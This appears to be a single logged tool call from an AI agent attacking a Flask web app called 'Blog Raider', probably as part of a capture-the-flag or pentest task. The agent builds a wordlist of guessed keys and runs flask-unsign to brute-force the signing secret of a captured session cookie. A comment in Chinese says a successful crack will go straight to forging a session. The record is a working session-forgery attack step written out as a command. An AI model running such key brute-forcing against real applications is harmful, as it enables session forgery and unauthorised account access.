# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~30s, 输出Found secret key即命中转伪造会话；失败则确认SECRET_KEY不可爆破并收口留档否定结论","directly_call_identifier":"app_name_mutation_secret_brute","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"printf '%s\\n' 'Blog Raider' 'blog raider' 'BlogRaider' 'BLOGRAIDER' 'blog_raider' 'blograider123' 'Blog-Raider' 'secret' 'supersecret' 'supersecretkey' 'you-will-never-guess' 'flask' 'flasksecret' 'dev' 'development' 'test' 'flag' 'challenge' 'ctf' 'pentest' 'mysecret' 'keyboard' 'secret!' 'password123' 'admin123' 'thisisasecret' 'iliketurtles' 'S3cr3t_K3y' \u003e /tmp/mut.txt \u0026\u0026 flask-unsign --unsign --cookie '.eJwlzkkOwjAMAMC_5MzBTuKl_QxyvAiuLT0h_g4S84J5t3sdeT7a_jquvLX7M9reODqgbS4coLaApApJ0CN0Y2TqYzLMLuCL2As7FmqQZRBNAVubkgaPrpZQ6i4zrObsJqriUmA9nSsJEUAdMXPpQFetdGq_yHXm8d-M9vkCgc8vDA.atXYkQ.FNXsxIxnsc2xuhL1THz0t9RdhDw' --wordlist /tmp/mut.txt --no-literal-eval 2\u003e\u00261 | grep -E 'Found|Failed'","timeout":60}}
```

